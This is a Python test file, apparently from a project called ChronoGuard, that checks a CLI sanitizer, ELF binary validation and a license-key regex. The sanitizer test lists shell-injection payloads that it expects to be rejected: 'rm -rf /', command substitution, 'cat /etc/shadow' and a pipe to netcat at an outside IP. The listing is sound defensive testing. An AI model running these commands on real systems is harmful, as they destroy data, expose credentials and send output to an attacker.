"""
ChronoGuard — Security Audit & Secret Hygiene Test Suite.

Verifies:
  - Remote command-injection prevention in CLI argument sanitizer
  - ELF magic header validation for custom user binaries
  - Path traversal prevention in run_id validation
  - Zero exposed QNX license keys in repository source & documentation files
"""

from __future__ import annotations

import re
import tempfile
import unittest
from pathlib import Path

from chronoguard.orchestrator import _RE_SAFE_RUN_ID, sanitize_cli_args, validate_elf_binary

_RE_QNX_KEY = re.compile(r"\b[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}\b")


class TestSecurityAndHygiene(unittest.TestCase):
    def test_sanitize_cli_args_allows_normal_flags(self) -> None:
        safe = sanitize_cli_args("--iterations 45 --warmup 10 --deadline-us 2500")
        self.assertEqual(safe, "--iterations 45 --warmup 10 --deadline-us 2500")

    def test_sanitize_cli_args_blocks_shell_injection(self) -> None:
        for payload in [
            "--iterations 10; rm -rf /",
            "--iterations $(whoami)",
            "--iterations `id`",
            "--mode baseline && cat /etc/shadow",
            "--mode baseline | nc 1.2.3.4 9999",
        ]:
            with self.assertRaises(ValueError, msg=f"Failed to reject payload: {payload}"):
                sanitize_cli_args(payload)

    def test_validate_elf_binary_rejects_non_elf_and_wrong_arch(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            fake = Path(td) / "script.sh"
            fake.write_text("#!/bin/sh\necho hi\n" + ("#" * 100), encoding="utf-8")
            with self.assertRaises(ValueError):
                validate_elf_binary(fake)

            # ELF64 LE with unsupported e_machine=3 (32-bit x86)
            wrong_arch = Path(td) / "wrong_arch"
            hdr = bytearray(64)
            hdr[0:4] = b"\x7fELF"
